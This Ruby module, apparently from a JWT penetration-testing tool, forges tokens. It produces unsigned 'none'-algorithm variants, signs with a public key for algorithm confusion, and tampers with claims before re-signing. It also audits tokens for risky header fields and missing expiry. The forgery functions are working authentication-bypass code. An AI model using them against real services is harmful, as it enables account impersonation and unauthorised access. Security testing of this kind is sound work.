require_relative "token"
require_relative "signer"
require_relative "codec"

module Forge
  module Attack
    module_function

    NONE_VARIANTS = %w[none None NONE nOnE].freeze

    def none_variants(token)
      NONE_VARIANTS.map do |alg|
        header = token.header.merge("alg" => alg)
        { "alg" => alg, "token" => unsigned(header, token.payload) }
      end
    end

    def unsigned(header, payload)
      "#{Codec.encode_json(header)}.#{Codec.encode_json(payload)}."
    end

    def confusion(token, public_pem)
      header = token.header.merge("alg" => "HS256")
      input = "#{Codec.encode_json(header)}.#{Codec.encode_json(token.payload)}"
      signature = Signer.hmac("HS256", public_pem, input)
      "#{input}.#{Codec.encode(signature)}"
    end

    def tamper(token, changes, secret: nil, algorithm: nil, none: false)
      payload = token.payload.is_a?(Hash) ? token.payload.merge(changes) : changes
      if none
        return unsigned(token.header.merge("alg" => "none"), payload)
      end

      algorithm ||= Signer.hmac?(token.algorithm) ? token.algorithm : "HS256"
      sign(payload, secret, algorithm, header: token.header)
    end

    def sign(payload, secret, algorithm, header: nil)
      raise ArgumentError, "a secret is required to sign" if secret.nil? || secret.empty?
      raise ArgumentError, "unsupported algorithm #{algorithm}" unless Signer.hmac?(algorithm)

      head = (header || {}).merge("alg" => algorithm.to_s.upcase, "typ" => "JWT")
      input = "#{Codec.encode_json(head)}.#{Codec.encode_json(payload)}"
      "#{input}.#{Codec.encode(Signer.hmac(algorithm, secret, input))}"
    end

    def audit(token)
      findings = []
      alg = token.algorithm
      if alg.empty?
        findings << severity("info", "the header declares no algorithm")
      elsif NONE_VARIANTS.map(&:downcase).include?(alg.downcase)
        findings << severity("critical", "algorithm is '#{alg}'; a server honouring it accepts unsigned tokens")
      elsif Signer.hmac?(alg)
        findings << severity("info", "#{alg} is symmetric; a weak secret can be recovered offline (try the crack command)")
      end

      findings.concat(header_findings(token.header))
      findings.concat(payload_findings(token.payload))
      findings
    end

    def header_findings(header)
      findings = []
      findings << severity("critical", "header embeds a 'jwk'; a server trusting it verifies attacker-chosen keys") if header.key?("jwk")
      findings << severity("high", "header sets 'jku' (#{header["jku"]}); key retrieval may be coerced to an attacker URL") if header.key?("jku")
      findings << severity("high", "header sets 'x5u' (#{header["x5u"]}); certificate retrieval may be coerced to an attacker URL") if header.key?("x5u")
      findings << severity("medium", "header sets 'kid' (#{header["kid"]}); test it for injection and path traversal") if header.key?("kid")
      findings
    end

    def payload_findings(payload)
      return [] unless payload.is_a?(Hash)

      findings = []
      if payload.key?("exp")
        findings << severity("info", "token expired at #{Time.at(payload["exp"].to_i).utc}") if payload["exp"].to_i < Time.now.to_i
      else
        findings << severity("medium", "payload has no 'exp'; the token never expires")
      end
      findings
    end

    def severity(level, message)
      { "severity" => level, "message" => message }
    end
  end
end
